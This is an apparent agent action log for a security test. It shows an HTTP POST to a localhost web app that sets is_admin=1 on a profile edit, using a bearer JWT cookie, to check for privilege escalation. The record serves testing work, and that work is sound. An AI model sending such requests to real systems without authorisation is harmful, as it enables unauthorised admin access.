# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证is_admin=1越权请求是否被后端接受","directly_call_identifier":"idor_privesc_is_admin_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32814/edit_profile/1\", \"method\": \"POST\", \"content-type\": \"application/x-www-form-urlencoded\", \"headers\": \"Cookie: access_token=\\\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzgwMTE0MzM1fQ.OWcgxL8pExgZd_I1sn4rniWLwEQoQVj16CUDL1JeNXk\\\"\", \"post-params\": \"name=demo\u0026is_admin=1\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10}","next_movements":[{"id":"idor_priv_esc_test","op":"doing"}]}
```

